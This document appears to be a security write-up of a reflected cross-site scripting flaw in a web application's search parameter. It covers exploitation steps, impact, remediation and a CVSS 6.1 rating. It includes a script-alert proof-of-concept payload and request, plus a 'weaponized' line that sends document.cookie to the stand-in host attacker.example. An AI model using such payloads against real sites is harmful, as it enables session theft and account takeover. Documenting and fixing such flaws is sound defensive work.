# Title: Reflected Cross-Site Scripting (XSS) in Search Function (HTML Context, Nothing Encoded)

## Description
The application is vulnerable to Reflected Cross-Site Scripting in the search functionality. The user-supplied `search` query parameter is reflected directly into the HTML response without any output encoding or sanitization. As a result, an attacker can inject arbitrary HTML/JavaScript that executes in the victim's browser within the application's origin.

## Steps to Exploit
1. Navigate to the home page and locate the search box.
2. Submit a benign search term and observe it reflected on the results page (e.g., "0 search results for '<term>'").
3. Replace the search term with a script payload.
4. Submit the request and observe the JavaScript executing.

## Proof of Concept

**Payload (search parameter):**
```html
<script>alert(1)</script>
```

**Request:**
```
GET /?search=<script>alert(1)</script> HTTP/1.1
```

**Reflected (vulnerable) response:**
```html
<h1>0 search results for '<script>alert(1)</script>'</h1>
```

The injected `<script>` tag is rendered as live markup and executes, popping an `alert(1)` dialog and confirming reflected XSS.

**Weaponized example (cookie theft):**
```html
<script>fetch('https://attacker.example/?c='+document.cookie)</script>
```

![5101](images/5101.png)
![5102](images/5102.png)
![5103](images/5103.png)

## Impact
- Execution of arbitrary JavaScript in victims' browsers within the app's origin.
- Theft of session cookies / tokens leading to account takeover.
- Capturing keystrokes and credentials, phishing, and UI redressing.
- Performing actions on behalf of the victim (CSRF-style requests).
- Loss of confidentiality and integrity of user sessions.

## Mitigation / Remediation
1. Apply context-aware output encoding (HTML-encode all user input reflected into HTML).
2. Implement a strong Content Security Policy (CSP) as defense-in-depth.
3. Validate and sanitize input on the server side.
4. Use framework auto-escaping mechanisms and avoid raw HTML insertion.

## CVSS Score
**CVSS v3.1 Score: 6.1 (Medium)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`

### CVSS Justification
- **Attack Vector: Network** — Delivered via a crafted URL.
- **Attack Complexity: Low** — A simple payload triggers execution.
- **Privileges Required: None** — No authentication required.
- **User Interaction: Required** — Victim must open the malicious link.
- **Scope: Changed** — Code executes in the victim's browser, a separate security context from the vulnerable server.
- **Confidentiality Impact: Low** — Access to cookies/session data in the victim's context.
- **Integrity Impact: Low** — Limited modification of content/actions in the victim's session.
- **Availability Impact: None** — No service disruption.
